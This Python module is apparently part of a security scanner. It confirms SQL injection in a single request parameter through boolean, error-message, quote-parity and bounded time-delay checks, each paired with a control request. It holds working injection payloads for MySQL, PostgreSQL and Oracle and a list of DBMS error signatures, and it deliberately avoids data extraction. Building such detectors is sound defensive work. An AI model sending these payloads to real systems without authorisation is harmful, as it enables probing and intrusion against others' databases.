"""SQL injection probe: boolean, error and time based, each with a control.

The probe confirms injection in ONE named parameter by differential
behaviour. It does not extract data: no UNION, no enumeration, no stacked
queries, no out-of-band channel. Every payload is a constant in this module
and none of them writes, deletes, reads a file or sleeps longer than
``DELAY_SECONDS``.

Request sequence (never more than ``MAX_REQUESTS``):

1. the valid value twice (baseline). A page that differs between the two (a
   request id, a clock, a fresh token) is compared on the part they share;
2. a TRUE / FALSE condition pair for each SQL context the value could sit in:
   a quoted string, a ``LIKE '%value%'`` pattern, a number (numeric value) and
   a column name (``ORDER BY value``). A pair that is a signal is sent a second
   time: a rate limiter or a page that changes now and then does not repeat;
3. a single quote. When that produces a DBMS error message, two quotes (the
   control: a balanced literal must not produce the message). When it breaks
   the server (5xx) without a message, two, three and four quotes: the server
   must break for the odd counts only;
4. only when asked (``allow_time``): one bounded delay payload per DBMS
   family, and for a slow answer the same payload with a zero delay and then
   the delay once more.

A positive verdict always rests on a control request that rules out
coincidence; anything the probe could not attribute is reported as
``vulnerable: null``.
"""

from __future__ import annotations

import difflib
import html
import json
import re
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import parse_qsl, quote, urlencode, urlsplit, urlunsplit

from buggy.capture.gateway import GatewayRefusal
from buggy.capture.probes.base import (
    Context,
    ProbeInputError,
    ProbeResult,
    _leaves,
    headers_of,
    require,
    set_path,
    similarity,
    text,
    with_cookie,
    with_header,
)
from buggy.capture.store import Capture

PROBE = "sqli"
VULN_CLASS = "injection"
CWE = "CWE-89"
REMEDIATION = (
    "Use parameterised queries (prepared statements / bound parameters) for every statement; "
    "do not build SQL from request data by concatenation or string formatting. Return a "
    "generic error page instead of the database's message."
)

MAX_REQUESTS = 15
LOCATIONS = ("query", "json", "form", "path", "header", "cookie")

# Two baselines less alike than this: the page changes by itself, nothing can be compared.
STABLE_SIMILARITY = 0.98
# The TRUE condition must leave the page as it was ...
TRUE_SIMILARITY = 0.95
# ... and the FALSE condition must change it clearly (or change the status).
FALSE_SIMILARITY = 0.80
# A page that differs between two identical requests is compared on this many units at most.
COMPARED_UNITS = 4000

BOOLEAN_STRING = ("' AND '1'='1", "' AND '1'='2")
BOOLEAN_NUMERIC = (" AND 1=1", " AND 1=2")
# Inside ``LIKE '%value%'`` (a search). The wildcard is put back first; the
# statement's own ``%'`` then ends the second pattern: '1' LIKE '1%' holds,
# '1' LIKE '2%' does not.
BOOLEAN_LIKE = ("%' AND '1' LIKE '1", "%' AND '1' LIKE '2")
# A column name (``ORDER BY value``: an identifier cannot be a bound parameter,
# so it is the place concatenation survives). The value is wrapped, not
# extended: TRUE sorts by the column as before, FALSE by nothing.
BOOLEAN_IDENTIFIER = (
    "(CASE WHEN 1=1 THEN {value} ELSE NULL END)",
    "(CASE WHEN 1=2 THEN {value} ELSE NULL END)",
)
QUOTE = "'"
QUOTE_PAIR = "''"

DELAY_SECONDS = 3
DELAY_MIN_EXTRA_MS = 2500.0  # the delayed answer must be at least this much slower
CONTROL_MAX_EXTRA_MS = 1000.0  # the zero-delay control must stay this close to the baseline

# One condition per DBMS family that waits ``{seconds}`` seconds exactly once
# (an uncorrelated subquery, so the wait does not multiply by the row count)
# and is then true. ``{seconds}`` is 3 for the proof and 0 for its control.
# SQL Server is absent on purpose: WAITFOR needs a stacked query, which is
# out of bounds for this probe. SQLite has no bounded delay at all.
TIME_CONDITIONS: tuple[tuple[str, str], ...] = (
    ("mysql", "3=(SELECT 3 FROM (SELECT SLEEP({seconds}) AS s) AS t WHERE t.s=0)"),
    ("postgresql", "3=(SELECT 3 FROM pg_sleep({seconds}))"),
    ("oracle", "3=(SELECT 3 FROM dual WHERE DBMS_PIPE.RECEIVE_MESSAGE(CHR(98),{seconds})=1)"),
)

_Q = r"(?:\"|')"  # the quote a DBMS puts around the offending token
# A stack frame inside an ORM's query runner for one dialect: the statement failed in the DBMS.
_ORM_FRAME = r"sequelize[/\\]lib[/\\]dialects[/\\]{dialect}[/\\]query\b"
ERROR_SIGNATURES: dict[str, tuple[str, ...]] = {
    "sqlite": (
        r"SQLITE_ERROR",
        r"sqlite3\.OperationalError",
        r"System\.Data\.SQLite\.SQLiteException",
        rf"near {_Q}[^\n]{{0,120}}{_Q}: syntax error",
        r"unrecognized token: ",
        _ORM_FRAME.format(dialect="sqlite"),
    ),
    "mysql": (
        r"You have an error in your SQL syntax",
        r"check the manual that corresponds to your (?:MySQL|MariaDB) server version",
        r"MySqlException|MySQLSyntaxErrorException",
        r"com\.mysql\.(?:cj\.)?jdbc",
        r"Warning\b[^\n]{0,80}\bmysqli?_",
        _ORM_FRAME.format(dialect="(?:mysql|mariadb)"),
    ),
    "postgresql": (
        r"unterminated quoted string at or near",
        rf"syntax error at or near {_Q}",
        r"org\.postgresql\.util\.PSQLException",
        r"Warning\b[^\n]{0,80}\bpg_(?:query|exec|send_query)\(",
        r"PG::SyntaxError|psycopg2\.errors\.",
        _ORM_FRAME.format(dialect="postgres"),
    ),
    "mssql": (
        r"Unclosed quotation mark after the character string",
        rf"Incorrect syntax near {_Q}",
        r"System\.Data\.SqlClient\.SqlException",
        r"com\.microsoft\.sqlserver\.jdbc\.SQLServerException",
        r"\[(?:ODBC )?SQL Server(?: Native Client [\d.]+)?\]|ODBC SQL Server Driver",
        _ORM_FRAME.format(dialect="mssql"),
    ),
    "oracle": (
        r"\bORA-\d{5}\b",
        r"quoted string not properly terminated",
        r"SQL command not properly ended",
        r"oracle\.jdbc\.|OracleException",
        _ORM_FRAME.format(dialect="oracle"),
    ),
}
_COMPILED: tuple[tuple[str, str, re.Pattern[str]], ...] = tuple(
    (family, pattern, re.compile(pattern, re.IGNORECASE))
    for family, patterns in ERROR_SIGNATURES.items()
    for pattern in patterns
)
_NUMERIC = re.compile(r"-?\d+(?:\.\d+)?")
_IDENTIFIER = re.compile(r"[A-Za-z_][A-Za-z0-9_.]*")
_WORD = re.compile(r"[^\s<>]+")
_MISSING = object()


class _BudgetExceeded(RuntimeError):
    """The request bound was reached; nothing more is sent."""


def error_signatures(body: str) -> list[tuple[str, str]]:
    """``(dbms family, pattern)`` for every DBMS error signature found in ``body``."""
    haystack = html.unescape(body[:200_000])
    return [(family, pattern) for family, pattern, regex in _COMPILED if regex.search(haystack)]


def _is_numeric(value: Any) -> bool:
    if isinstance(value, bool):
        return False
    if isinstance(value, (int, float)):
        return True
    return isinstance(value, str) and _NUMERIC.fullmatch(value) is not None


def _get_path(document: dict[str, Any], path: str) -> Any:
    cursor: Any = document
    for part in path.split("."):
        if not isinstance(cursor, dict) or part not in cursor:
            return _MISSING
        cursor = cursor[part]
    return cursor


def _replace_pair(pairs: list[tuple[str, str]], name: str, value: str) -> list[tuple[str, str]]:
    """``pairs`` with the first ``name`` set to ``value`` (appended when absent)."""
    out: list[tuple[str, str]] = []
    done = False
    for key, old in pairs:
        if key == name and not done:
            out.append((key, value))
            done = True
        else:
            out.append((key, old))
    if not done:
        out.append((name, value))
    return out


@dataclass(frozen=True)
class _Target:
    """Where the parameter lives and how to build a request that carries a value in it."""

    method: str
    url: str
    location: str
    parameter: str
    headers: dict[str, str]
    json_body: dict[str, Any] | None
    form_pairs: list[tuple[str, str]]
    raw_body: str | None
    value: Any

    @classmethod
    def from_params(cls, params: dict[str, Any]) -> _Target:
        require(params, "url", "parameter")
        url, parameter = str(params["url"]), str(params["parameter"])
        method = str(params.get("method") or "GET").upper()
        location = str(params.get("location") or "query").lower()
        if location not in LOCATIONS:
            raise ProbeInputError(f"location must be one of {', '.join(LOCATIONS)}")
        headers = headers_of(params.get("headers"))
        body = params.get("body")
        json_body: dict[str, Any] | None = None
        form_pairs: list[tuple[str, str]] = []
        raw_body: str | None = None
        found: Any = _MISSING

        if location in ("header", "cookie", "path"):
            # Nothing in the request reveals a baseline for a header, a cookie or
            # a path segment, so the caller must give ``value``; the body stays
            # untouched.
            raw_body = None if body in (None, "") else _as_text(body)
            if location == "path" and "{" + parameter + "}" not in url.partition("?")[0]:
                raise ProbeInputError(
                    f"location is path: the url path must contain the placeholder {{{parameter}}}"
                )
        elif location == "query":
            raw_body = None if body in (None, "") else _as_text(body)
            for key, old in parse_qsl(urlsplit(url).query, keep_blank_values=True):
                if key == parameter:
                    found = old
                    break
        elif location == "json":
            if isinstance(body, str) and body.strip():
                try:
                    body = json.loads(body)
                except ValueError as exc:
                    raise ProbeInputError("body is not valid JSON") from exc
            if body in (None, ""):
                body = {}
            if not isinstance(body, dict):
                raise ProbeInputError("body must be a JSON object when location is json")
            json_body = body
            found = _get_path(json_body, parameter)
            headers = {"Content-Type": "application/json", **headers}
        else:
            if isinstance(body, dict):
                form_pairs = [(str(k), str(v)) for k, v in body.items()]
            elif body in (None, ""):
                form_pairs = []
            elif isinstance(body, str):
                form_pairs = parse_qsl(body, keep_blank_values=True)
            else:
                raise ProbeInputError("body must be a form string or an object of fields")
            for key, old in form_pairs:
                if key == parameter:
                    found = old
                    break
            headers = {"Content-Type": "application/x-www-form-urlencoded", **headers}

        value = params.get("value")
        if value is None:
            value = found
        if value is _MISSING or value is None or isinstance(value, (dict, list)):
            raise ProbeInputError(
                f"value is required: give a valid baseline value for {parameter!r} "
                f"(it is not present in the {location})"
            )
        return cls(method, url, location, parameter, headers, json_body, form_pairs, raw_body, value)  # fmt: skip

    @property
    def numeric(self) -> bool:
        return _is_numeric(self.value)

    def inject(self, suffix: str) -> str:
        """The baseline value with a payload appended."""
        return f"{self.value}{suffix}"

    def request(self, value: Any) -> tuple[str, str | None]:
        """``(url, body)`` of the request that carries ``value`` in the parameter."""
        if self.location in ("header", "cookie"):
            return self.url, self.raw_body  # the value rides in the headers, not here
        if self.location == "path":
            segment = quote(str(value), safe="")
            return self.url.replace("{" + self.parameter + "}", segment), self.raw_body
        if self.location == "query":
            parts = urlsplit(self.url)
            pairs = parse_qsl(parts.query, keep_blank_values=True)
            query = urlencode(_replace_pair(pairs, self.parameter, str(value)))
            return urlunsplit(parts._replace(query=query)), self.raw_body
        if self.location == "json":
            return self.url, json.dumps(set_path(self.json_body or {}, self.parameter, value))
        return self.url, urlencode(_replace_pair(self.form_pairs, self.parameter, str(value)))

    def headers_for(self, value: Any) -> dict[str, str]:
        """The request headers for one sent value: the payload goes here for a header or cookie."""
        if self.location == "header":
            return with_header(self.headers, self.parameter, str(value))
        if self.location == "cookie":
            return with_cookie(self.headers, self.parameter, str(value))
        return self.headers


def _as_text(body: Any) -> str:
    return json.dumps(body) if isinstance(body, (dict, list)) else str(body)


@dataclass
class _Run:
    """One execution: sends through the gateway, counts, and remembers which capture is which."""

    ctx: Context
    target: _Target
    evidence: list[str] = field(default_factory=list)
    captures: dict[str, str] = field(default_factory=dict)
    payloads: dict[str, Any] = field(default_factory=dict)
    info: dict[str, Any] = field(default_factory=dict)
    unresolved: list[str] = field(default_factory=list)
    technique: str | None = None
    dbms_guess: str | None = None

    @property
    def left(self) -> int:
        return MAX_REQUESTS - len(self.evidence)

    def send(self, role: str, value: Any, note: str) -> Capture:
        if self.left <= 0:
            raise _BudgetExceeded(role)
        url, body = self.target.request(value)
        self.payloads[role] = value
        capture = self.ctx.send(
            self.target.method, url, headers=self.target.headers_for(value), body=body, note=note
        )
        self.evidence.append(capture.id)
        self.captures[role] = capture.id
        return capture

    def result(self, vulnerable: bool | None, summary: str) -> ProbeResult:
        details: dict[str, Any] = {
            "technique": self.technique,
            "dbms_guess": self.dbms_guess,
            "method": self.target.method,
            "location": self.target.location,
            "parameter": self.target.parameter,
            "requests_sent": len(self.evidence),
            "max_requests": MAX_REQUESTS,
            "captures": dict(self.captures),
            "payloads": dict(self.payloads),
            **self.info,
        }
        if self.unresolved:
            details["unresolved"] = list(self.unresolved)
        return ProbeResult(
            PROBE, VULN_CLASS, CWE, vulnerable, summary, list(self.evidence), details, REMEDIATION
        )


def _units(capture: Capture) -> list[str]:
    """A response as comparable units: the leaves of a JSON document, else its words."""
    body = text(capture)
    try:
        document = json.loads(body)
    except ValueError:
        document = None
    if isinstance(document, (dict, list)):
        return [f"{path}={value}" for path, value in _leaves(document)][:COMPARED_UNITS]
    return _WORD.findall(body)[:COMPARED_UNITS]


def _shared(left: list[str], right: list[str]) -> list[str]:
    """The units of ``left`` that ``right`` has too, in the same order."""
    # autojunk stays on: without it a long page of repeated tags takes seconds to align.
    blocks = difflib.SequenceMatcher(None, left, right).get_matching_blocks()
    return [unit for block in blocks for unit in left[block.a : block.a + block.size]]


@dataclass(frozen=True)
class _Reference:
    """The baseline that the answer to a payload is compared with.

    Two identical requests rarely get identical pages: a request id, a clock
    or a fresh CSRF token differs every time. When the two baselines differ,
    only what they share (``stable``) is compared, and the rest counts as the
    page's own noise.
    """

    baseline: Capture
    stable: list[str] | None = None  # None: the baselines were alike, whole bodies are compared
    noise: int = 0

    @classmethod
    def of(cls, first: Capture, second: Capture, stability: float) -> _Reference:
        if stability >= STABLE_SIMILARITY:
            return cls(first)
        units = _units(first)
        stable = _shared(units, _units(second))
        return cls(first, stable, len(units) - len(stable))

    @property
    def comparable(self) -> bool:
        return self.stable is None or bool(self.stable)

    def similarity(self, other: Capture) -> float:
        if self.stable is None:
            return similarity(self.baseline, other)
        units = _units(other)
        kept = len(_shared(self.stable, units))
        return round(kept / max(len(self.stable), len(units) - self.noise), 3)


def _boolean_pairs(target: _Target) -> list[tuple[str, str, str]]:
    """``(context, TRUE value, FALSE value)`` for each SQL context the value could sit in."""
    pairs = [("string", BOOLEAN_STRING), ("like", BOOLEAN_LIKE)]
    if target.numeric:
        pairs.insert(0, ("numeric", BOOLEAN_NUMERIC))
    out = [(name, target.inject(true), target.inject(false)) for name, (true, false) in pairs]
    if _IDENTIFIER.fullmatch(str(target.value)):
        true, false = (wrapped.format(value=target.value) for wrapped in BOOLEAN_IDENTIFIER)
        out.append(("identifier", true, false))
    return out


def _failed(capture: Capture) -> bool:
    """No usable answer: a transport error, or the server itself broke."""
    return bool(capture.error) or capture.status is None or capture.status >= 500


def _outcome(capture: Capture) -> str:
    return capture.error or f"HTTP {capture.status}"


def sqli(ctx: Context, params: dict[str, Any]) -> ProbeResult:
    """Is one named parameter injectable into a SQL statement?"""
    target = _Target.from_params(params)
    allow_time = params.get("allow_time") is True or str(params.get("allow_time")).lower() == "true"
    run = _Run(ctx, target)
    run.info["allow_time"] = allow_time
    try:
        return _examine(run, allow_time)
    except GatewayRefusal as refusal:
        run.info["refusal"] = refusal.to_dict()
        return run.result(
            None,
            f"the gateway refused a request ({refusal.code}) after {len(run.evidence)} sent; "
            "cannot tell",
        )
    except _BudgetExceeded as exc:
        return run.result(
            None, f"the request bound ({MAX_REQUESTS}) was reached before {exc}; cannot tell"
        )


def _examine(run: _Run, allow_time: bool) -> ProbeResult:
    target = run.target

    # 1. Baseline, twice.
    first = run.send("baseline", target.value, "baseline (valid value)")
    if _failed(first):
        return run.result(
            None, f"the baseline request failed ({_outcome(first)}); nothing to compare against"
        )
    second = run.send("baseline_repeat", target.value, "baseline repeated (is the page stable?)")
    stability = similarity(first, second)
    baseline_ms = max(first.elapsed_ms, second.elapsed_ms)
    run.info["baseline"] = {
        "status": first.status,
        "repeat_status": second.status,
        "similarity": stability,
        "elapsed_ms": round(baseline_ms, 1),
    }
    if _failed(second) or second.status != first.status:
        return run.result(
            None,
            "the page is unstable: two identical requests answered differently "
            f"({_outcome(first)} / {_outcome(second)}, similarity {stability}); cannot compare",
        )
    reference = _Reference.of(first, second, stability)
    run.info["baseline"]["compared"] = (
        "the whole response" if reference.stable is None else "what two identical requests share"
    )

    # 2. Boolean pair(s). The error and time checks below do not compare pages,
    # so they run whatever the page does between two identical requests.
    run.info["boolean"] = []
    pairs = _boolean_pairs(target)
    if not reference.comparable:
        pairs = []
        run.unresolved.append(
            "two identical requests share nothing, so the boolean checks have nothing to compare"
        )
    for name, true_value, false_value in pairs:
        entry = _pair(run, reference, name, true_value, false_value)
        run.info["boolean"].append(entry)
        if not entry.pop("answered"):
            run.unresolved.append(f"a boolean ({name}) request got no answer")
            continue
        if not entry["positive"]:
            if 429 in (entry["true_status"], entry["false_status"]) and first.status != 429:
                run.unresolved.append(f"a boolean ({name}) request was rate limited (HTTP 429)")
            continue
        # One different answer to FALSE is not proof: a rate limiter that runs out
        # there, or a page that changes now and then, gives the same picture once.
        repeat = _pair(run, reference, name, true_value, false_value, repeat=True)
        entry["repeat"] = repeat
        if not (repeat.pop("answered") and repeat["positive"]):
            entry["positive"] = False
            run.unresolved.append(
                f"the boolean ({name}) difference did not repeat: sent again, TRUE answered HTTP "
                f"{repeat['true_status']} (similarity {repeat['true_similarity']}) and FALSE HTTP "
                f"{repeat['false_status']} (similarity {repeat['false_similarity']})"
            )
            continue
        run.technique = "boolean"
        return run.result(
            True,
            f"{target.parameter!r} is evaluated as SQL ({name} context): twice, a TRUE "
            f"condition leaves the response unchanged (similarity {entry['true_similarity']}) "
            f"and the matching FALSE condition changes it (HTTP {entry['false_status']}, "
            f"similarity {entry['false_similarity']})",
        )

    # 3. Error signature, with the balanced-quote control.
    quote = run.send("error_quote", target.inject(QUOTE), "single quote (unbalanced)")
    known = set(error_signatures(text(first)))
    fresh = [hit for hit in error_signatures(text(quote)) if hit not in known]
    error: dict[str, Any] = {
        "quote_status": quote.status,
        "signatures": [pattern for _family, pattern in fresh],
        "signature_dbms": sorted({family for family, _pattern in fresh}),
        "confirmed": False,
    }
    run.info["error"] = error
    guess = fresh[0][0] if fresh else None
    if quote.error:
        run.unresolved.append("the single-quote request got no answer")
    elif fresh:
        control = run.send("error_control", target.inject(QUOTE_PAIR), "two quotes (control)")
        in_control = [hit for hit in error_signatures(text(control)) if hit not in known]
        error["control_status"] = control.status
        error["control_signatures"] = [pattern for _family, pattern in in_control]
        if control.error:
            run.unresolved.append("the two-quote control got no answer")
        elif not in_control:
            error["confirmed"] = True
            run.technique, run.dbms_guess = "error", guess
            return run.result(
                True,
                f"a single quote in {target.parameter!r} produces a {guess} error message "
                f"(HTTP {quote.status}) and two quotes do not (HTTP {control.status}): the "
                "value reaches the SQL statement unescaped",
            )
        else:
            run.unresolved.append(
                "a DBMS error message appears for one quote AND for two quotes, so it cannot "
                "be attributed to an unbalanced SQL literal"
            )
    elif quote.status is not None and quote.status >= 500:
        # A production error page: no message, but the server broke. An unbalanced
        # literal breaks it for every odd number of quotes and for no even number.
        statuses = [quote.status]
        for count, role in ((2, "error_control"), (3, "error_quote_3"), (4, "error_control_4")):
            capture = run.send(role, target.inject(QUOTE * count), f"{count} quotes")
            statuses.append(capture.status)
            broke = capture.status is None or capture.status >= 500
            if capture.error or broke != bool(count % 2):
                break
        error["parity_statuses"] = statuses
        if capture.error:
            run.unresolved.append("a quote-parity request got no answer")
        elif len(statuses) == 4 and not broke:
            error["confirmed"] = True
            run.technique = "error_parity"
            return run.result(
                True,
                f"{target.parameter!r} reaches a quoted literal unescaped: the server breaks for "
                f"one and for three quotes (HTTP {statuses[0]}, {statuses[2]}) and answers two "
                f"and four quotes, which are balanced (HTTP {statuses[1]}, {statuses[3]}). The "
                "error page names no DBMS",
            )
        else:
            error["note"] = (
                f"the single quote broke the server (HTTP {quote.status}) without a DBMS error "
                "message, and not by its being unbalanced; not counted as a signal"
            )
    elif quote.status != first.status:
        error["note"] = (
            f"the single quote changed the status ({first.status} -> {quote.status}) without a "
            "DBMS error message; not counted as a signal"
        )

    # 4. Time delay, only on request and only with what is left of the request bound.
    if allow_time:
        outcome = _time_signal(run, baseline_ms, guess)
        if outcome is not None:
            return outcome

    if run.unresolved:
        return run.result(None, "cannot tell: " + "; ".join(run.unresolved))
    checked = "boolean, error" + (" and time" if allow_time else "")
    return run.result(
        False,
        f"no SQL injection signal in {target.parameter!r}: the {checked} checks were all negative",
    )


def _pair(
    run: _Run,
    reference: _Reference,
    name: str,
    true_value: str,
    false_value: str,
    *,
    repeat: bool = False,
) -> dict[str, Any]:
    """Send one TRUE / FALSE pair. ``positive``: TRUE kept the page and FALSE changed it."""
    # The repeat's notes are worded apart: a capture is looked up by "TRUE condition".
    role, what = ("_repeat", "again ") if repeat else ("", "condition ")
    true = run.send(f"boolean_true_{name}{role}", true_value, f"TRUE {what}({name} context)")
    false = run.send(f"boolean_false_{name}{role}", false_value, f"FALSE {what}({name} context)")
    status = reference.baseline.status
    seen: dict[str, Any] = {
        "variant": name,
        "true_status": true.status,
        "false_status": false.status,
        "true_similarity": reference.similarity(true),
        "false_similarity": reference.similarity(false),
        "answered": not (true.error or false.error),
    }
    true_holds = true.status == status and seen["true_similarity"] >= TRUE_SIMILARITY
    false_differs = false.status != status or seen["false_similarity"] < FALSE_SIMILARITY
    # 429 is a rate limiter's answer, whatever the request carried.
    seen["positive"] = seen["answered"] and true_holds and false_differs and false.status != 429
    return seen


def _time_signal(run: _Run, baseline_ms: float, preferred: str | None) -> ProbeResult | None:
    """Try the bounded delay payloads; a result ends the probe, ``None`` means negative."""
    target = run.target
    conditions = sorted(TIME_CONDITIONS, key=lambda item: item[0] != preferred)
    # A slow answer needs its control and its repeat, so two requests are kept back.
    affordable = max(0, min(len(conditions), run.left - 2))
    timing: dict[str, Any] = {
        "baseline_ms": round(baseline_ms, 1),
        "delay_seconds": DELAY_SECONDS,
        "tried": [],
        "skipped_for_request_bound": [family for family, _ in conditions[affordable:]],
    }
    run.info["time"] = timing

    def payload(condition: str, seconds: int) -> str:
        expression = condition.format(seconds=seconds)
        if target.numeric:
            return target.inject(f" AND {expression}")
        return target.inject(f"' AND {expression} AND '1'='1")

    for family, condition in conditions[:affordable]:
        delayed = run.send(
            f"time_delay_{family}", payload(condition, DELAY_SECONDS), f"{family} 3 s delay"
        )
        extra = delayed.elapsed_ms - baseline_ms
        entry: dict[str, Any] = {"dbms": family, "delay_extra_ms": round(extra, 1)}
        timing["tried"].append(entry)
        if delayed.error:
            run.unresolved.append(f"the {family} delay request got no answer; timing stopped")
            return None
        if extra < DELAY_MIN_EXTRA_MS:
            continue
        control = run.send(
            f"time_control_{family}", payload(condition, 0), f"{family} zero delay (control)"
        )
        control_extra = control.elapsed_ms - baseline_ms
        entry["control_extra_ms"] = round(control_extra, 1)
        if not control.error and control_extra <= CONTROL_MAX_EXTRA_MS:
            # One slow answer can be a stall of the server's own: the delay must repeat.
            again = run.send(
                f"time_delay_{family}_repeat",
                payload(condition, DELAY_SECONDS),
                f"{family} 3 s delay again",
            )
            entry["repeat_extra_ms"] = round(again.elapsed_ms - baseline_ms, 1)
            if again.error or entry["repeat_extra_ms"] < DELAY_MIN_EXTRA_MS:
                return run.result(
                    None,
                    f"the {family} delay payload was slow once (+{round(extra / 1000, 1)} s) and "
                    "not when sent again: timing is unreliable; cannot tell",
                )
            run.technique, run.dbms_guess = "time", family
            return run.result(
                True,
                f"a {DELAY_SECONDS} s {family} delay in {target.parameter!r} slows the response "
                f"by {round(extra / 1000, 1)} s, twice, while the same payload with a zero delay "
                f"does not ({round(control_extra / 1000, 1)} s)",
            )
        return run.result(
            None,
            f"the {family} delay payload was slow (+{round(extra / 1000, 1)} s) but so was its "
            f"zero-delay control (+{round(control_extra / 1000, 1)} s): timing is unreliable; "
            "cannot tell",
        )
    return None


__all__ = [
    "BOOLEAN_IDENTIFIER",
    "BOOLEAN_LIKE",
    "BOOLEAN_NUMERIC",
    "BOOLEAN_STRING",
    "DELAY_SECONDS",
    "ERROR_SIGNATURES",
    "MAX_REQUESTS",
    "TIME_CONDITIONS",
    "error_signatures",
    "sqli",
]
